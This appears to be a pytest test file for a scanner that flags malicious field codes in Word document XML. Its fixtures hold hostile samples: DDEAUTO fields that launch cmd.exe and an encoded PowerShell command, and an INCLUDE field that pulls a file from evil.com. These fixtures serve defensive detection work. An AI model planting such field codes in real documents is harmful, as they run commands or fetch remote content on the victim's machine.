"""Tests for xml_scanner.py — field code detection."""

import os
import tempfile

import pytest

from analyzer.xml_scanner import XMLContentScanner


@pytest.fixture
def scanner():
    return XMLContentScanner()


@pytest.fixture
def temp_extracted():
    td = tempfile.mkdtemp()
    doc = b"""\
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>Clean text</w:t></w:r></w:p></w:body>
</w:document>"""
    os.makedirs(os.path.join(td, "word"), exist_ok=True)
    with open(os.path.join(td, "word", "document.xml"), "wb") as f:
        f.write(doc)
    yield td


class TestXMLContentScanner:
    def test_scan_clean_returns_empty(self, scanner, temp_extracted):
        findings = scanner.scan(temp_extracted)
        assert findings == []

    def test_detects_ddeauto_field(self, scanner):
        td = tempfile.mkdtemp()
        doc = b"""\
<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p>
      <w:r><w:instrText> DDEAUTO c:\\\\windows\\\\cmd.exe "/c calc" </w:instrText></w:r>
    </w:p>
  </w:body>
</w:document>"""
        os.makedirs(os.path.join(td, "word"), exist_ok=True)
        with open(os.path.join(td, "word", "document.xml"), "wb") as f:
            f.write(doc)

        findings = scanner.scan(td)
        assert len(findings) >= 1
        assert any(f.vector == "DDE_FIELD" for f in findings)

    def test_detects_dde_with_powershell(self, scanner):
        td = tempfile.mkdtemp()
        doc = b"""\
<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body>
    <w:p>
      <w:r><w:instrText> DDEAUTO powershell -enc SQBFAcgAIAA= </w:instrText></w:r>
    </w:p>
  </w:body>
</w:document>"""
        os.makedirs(os.path.join(td, "word"), exist_ok=True)
        with open(os.path.join(td, "word", "document.xml"), "wb") as f:
            f.write(doc)

        findings = scanner.scan(td)
        assert any(f.vector == "DDE_FIELD" and f.severity == "CRITICAL" and f.score == 40 for f in findings)

    def test_detects_include_field(self, scanner):
        td = tempfile.mkdtemp()
        doc = b"""\
<?xml version="1.0" encoding="UTF-8"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:instrText> INCLUDE "http://evil.com/file.txt" </w:instrText></w:r></w:p></w:body>
</w:document>"""
        os.makedirs(os.path.join(td, "word"), exist_ok=True)
        with open(os.path.join(td, "word", "document.xml"), "wb") as f:
            f.write(doc)

        findings = scanner.scan(td)
        assert any(f.vector == "SUSPICIOUS_FIELD" for f in findings)
